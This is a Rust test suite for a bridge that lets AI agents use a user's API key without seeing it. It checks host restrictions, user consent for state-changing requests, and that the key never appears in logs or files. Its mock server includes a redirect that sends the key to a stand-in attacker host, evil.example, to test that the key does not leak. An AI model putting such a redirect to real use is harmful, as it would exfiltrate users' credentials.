//! Keys of the user that agents use and never see. The server here is a stand-in
//! without a certificate, which only builds for tests go to.

mod support;

use std::io::{Read as _, Write as _};
use std::net::TcpListener;
use std::path::Path;
use std::sync::mpsc;

use base64::Engine as _;
use serde_json::{Value, json};
use support::{Bridge, Client, text};

/// Not text, and more than is shown.
const SOUND: [u8; 3_000_000] = [0xff; 3_000_000];
/// Part of it is looked for everywhere, so it is no word that a program has in it, as the names of colours are.
const VALUE: &str = "sk-test/4242+plumtree&quince";

/// Says what it was asked, in all the ways a careless server might.
fn server() -> (String, mpsc::Receiver<String>) {
    let listener = TcpListener::bind("127.0.0.1:0").unwrap();
    let host = format!("127.0.0.1:{}", listener.local_addr().unwrap().port());
    let (sender, asked) = mpsc::channel();
    std::thread::spawn(move || {
        for stream in listener.incoming() {
            let mut stream = stream.unwrap();
            let mut read = Vec::new();
            let mut piece = [0; 4096];
            while !read.windows(4).any(|part| part == b"\r\n\r\n") {
                let count = stream.read(&mut piece).unwrap();
                read.extend_from_slice(&piece[..count]);
            }
            let head = String::from_utf8_lossy(&read).into_owned();
            sender.send(head.clone()).ok();
            let packed = base64::prelude::BASE64_STANDARD.encode(format!("me:{VALUE}"));
            if head.contains("/sound") {
                let head = format!("HTTP/1.1 200 OK\r\nContent-Length: {}\r\nConnection: close\r\n\r\n", SOUND.len());
                stream.write_all(&[head.as_bytes(), &SOUND[..]].concat()).ok();
                continue;
            }
            let body = json!({"head": head, "raw": VALUE, "packed": packed}).to_string();
            let (status, more) = match head.contains("/away") {
                true => {
                    ("302 Found", format!("Location: http://evil.example/?key={VALUE}\r\nSet-Cookie: a={VALUE}\r\n"))
                }
                false => ("200 OK", String::new()),
            };
            let head =
                format!("HTTP/1.1 {status}\r\n{more}Content-Length: {}\r\nConnection: close\r\n\r\n", body.len());
            stream.write_all(format!("{head}{body}").as_bytes()).ok();
        }
    });
    (host, asked)
}

struct Bench {
    bridge: Bridge,
    app: Client,
    sid: String,
}

impl Bench {
    fn new() -> Self {
        let bridge = Bridge::start_with(vec![("TIVE_SECRETS_PLAIN".into(), "1".into())]);
        let config = json!({"port": bridge.port(), "token": support::TOKEN}).to_string();
        std::fs::write(bridge.dir.join("state/config.json"), config).unwrap();
        let mut app = bridge.connect();
        // It may do everything here, which is no leave to act elsewhere.
        let (sid, _) = app.new_chat(&bridge.project("a"));
        Self { bridge, app, sid }
    }

    /// As the agent of the chat runs it, beside this one.
    fn tive(&self, words: &[&str]) -> std::thread::JoinHandle<(i32, String)> {
        let mut command = std::process::Command::new(env!("CARGO_BIN_EXE_tive-bridge"));
        command.args(words).current_dir(self.bridge.project("a"));
        command.env("TIVE_HOME", self.bridge.dir.join("state")).env("TIVE_CHAT", &self.sid);
        std::thread::spawn(move || {
            let ran = command.output().unwrap();
            let said = [ran.stdout, ran.stderr].map(|said| String::from_utf8_lossy(&said).into_owned()).concat();
            (ran.status.code().unwrap_or(-1), said)
        })
    }

    fn question(&mut self, from: usize) -> Value {
        let sid = self.sid.clone();
        self.app.wait_meta(from, &sid, "a question", |meta| meta["dialog"].is_object())["dialog"].clone()
    }

    fn say(&mut self, value: &str) {
        self.app.send(json!({"type": "ui_response", "sid": self.sid, "value": value}));
    }

    fn give(&mut self, host: &str) {
        let from = self.app.mark();
        let asked = self.tive(&["secret", "ask", "KEY", "--host", host, "--why", "to read"]);
        let card = self.question(from);
        self.app.send(json!({"type": "secret_give", "sid": self.sid, "id": card["id"], "value": VALUE}));
        let (code, said) = asked.join().unwrap();
        assert_eq!(code, 0, "{said}");
        assert!(said.contains("The user gave it") && !said.contains(VALUE), "{said}");
    }
}

/// Whether a file anywhere in it has this.
fn holds(folder: &Path, wanted: &[u8]) -> Option<std::path::PathBuf> {
    std::fs::read_dir(folder).unwrap().flatten().find_map(|entry| {
        let path = entry.path();
        match path.is_dir() {
            true => holds(&path, wanted),
            false => std::fs::read(&path).ok()?.windows(wanted.len()).any(|part| part == wanted).then_some(path),
        }
    })
}

#[test]
fn an_agent_uses_a_secret_that_nobody_can_read_anywhere() {
    let (host, asked) = server();
    let mut bench = Bench::new();
    let mut other = bench.bridge.connect();
    other.open(&bench.sid);
    bench.give(&host);
    let url = format!("http://{host}/v1/me");
    // Giving it for this chat was the leave to read with it.
    let (code, said) = bench.tive(&["secret", "request", "KEY", &url]).join().unwrap();
    assert_eq!(code, 0, "{said}");
    let head = asked.recv().unwrap();
    assert!(head.to_lowercase().contains(&format!("authorization: bearer {VALUE}").to_lowercase()), "{head}");
    assert!(said.contains("‹KEY›") && !said.contains(VALUE) && !said.contains("plumtree"), "{said}");
    let sound = bench.bridge.project("a").join("a.mp3");
    let words = ["secret", "request", "KEY", &format!("http://{host}/sound"), "--output", "a.mp3"];
    let (code, said) = bench.tive(&words).join().unwrap();
    assert!(code == 0 && said.contains("Saved 3000000 bytes"), "{said}");
    assert!(std::fs::read(&sound).unwrap() == SOUND);
    asked.recv().unwrap();
    // The next address is not gone to, and says nothing either.
    let (_, said) = bench.tive(&["secret", "request", "KEY", &format!("http://{host}/away"), "--json"]).join().unwrap();
    assert!(said.contains("302") && said.contains("‹KEY›") && !said.contains("plumtree"), "{said}");
    assert!(!said.to_lowercase().contains("cookie"), "{said}");
    // Nor does the bridge tell anyone, whatever it is asked, or write it down.
    for words in [&["secret", "list", "--json"][..], &["report"], &["logs", "--lines", "500"], &["api", "secrets"]] {
        let (_, said) = bench.tive(words).join().unwrap();
        assert!(!said.contains("plumtree"), "{words:?}: {said}");
    }
    other.listen(std::time::Duration::from_millis(300));
    bench.app.listen(std::time::Duration::from_millis(100));
    for frame in other.frames.iter().chain(&bench.app.frames) {
        assert!(!frame.to_string().contains("plumtree"), "{frame}");
    }
    #[cfg(unix)]
    bench.bridge.stop();
    assert_eq!(holds(&bench.bridge.dir, b"plumtree"), None);
}

#[test]
fn it_goes_nowhere_else_and_changes_nothing_without_a_yes() {
    let (host, asked) = server();
    let mut bench = Bench::new();
    bench.give(&host);
    let (elsewhere, other) = server();
    for url in [format!("http://{elsewhere}/"), "https://example.com/".into()] {
        let (code, said) = bench.tive(&["secret", "request", "KEY", &url]).join().unwrap();
        assert!(code == 2 && said.contains("not allowed to go anywhere but"), "{code} {said}");
    }
    assert!(other.try_recv().is_err());
    // It may do everything here, but this is not here.
    let url = format!("http://{host}/v1/pay");
    for (answer, works) in [("No", false), ("Allow once", true), ("Allow in this chat", true)] {
        let from = bench.app.mark();
        let ran = bench.tive(&["secret", "request", "KEY", "POST", &url, "--data", r#"{"amount": 5}"#]);
        let card = bench.question(from);
        assert!(
            text(&card, "message").contains("POST") && text(&card, "message").contains(r#"{"amount": 5}"#),
            "{card}"
        );
        bench.say(answer);
        assert_eq!(ran.join().unwrap().0 == 0, works, "{answer}");
        assert_eq!(asked.try_recv().is_ok(), works, "{answer}");
    }
    let (code, said) = bench.tive(&["secret", "request", "KEY", "DELETE", &url]).join().unwrap();
    assert_eq!(code, 0, "allowed for the chat: {said}");
    // Another chat of the project knows of it, and has to ask to use it.
    bench.sid = bench.app.new_chat(&bench.bridge.project("a")).0;
    let from = bench.app.mark();
    let ran = bench.tive(&["secret", "request", "KEY", &url]);
    bench.question(from);
    bench.say("No");
    assert_eq!(ran.join().unwrap().0, 4);
    bench.tive(&["secret", "forget", "KEY"]).join().unwrap();
    assert_eq!(bench.tive(&["secret", "request", "KEY", &url]).join().unwrap().0, 3);
}

#[test]
fn a_no_is_a_no_and_what_is_typed_on_a_notice_is_no_message() {
    let mut bench = Bench::new();
    let from = bench.app.mark();
    let ran = bench.tive(&["secret", "ask", "KEY", "--host", "api.example.com"]);
    let card = bench.question(from);
    assert_eq!((text(&card, "method"), &card["options"]), ("secret", &json!(["No"])));
    let sid = bench.sid.clone();
    // Whoever types it into a notice has not said it to the agent.
    let from = bench.app.mark();
    bench.app.send(json!({"type": "notice_answer", "sid": sid, "text": VALUE, "id": "n"}));
    assert_eq!(bench.app.wait_type(from, "answered")["ok"], false);
    bench.app.send(json!({"type": "secret_give", "sid": sid, "id": card["id"], "value": "short"}));
    let why = bench.app.wait(from, "why not", |f| f["cmd"] == "secret_give");
    assert!(text(&why, "message").contains("too short"), "{why}");
    bench.say("No");
    let (code, said) = ran.join().unwrap();
    assert!(code == 4 && said.contains("does not want to give"), "{code} {said}");
    assert!(bench.app.messages(&sid).is_empty());
    // The value is not for the command line either, and is not said again.
    let (code, said) = bench.tive(&["secret", "ask", "KEY", VALUE, "--host", "api.example.com"]).join().unwrap();
    assert!(code == 2 && !said.contains("plumtree"), "{code} {said}");
}
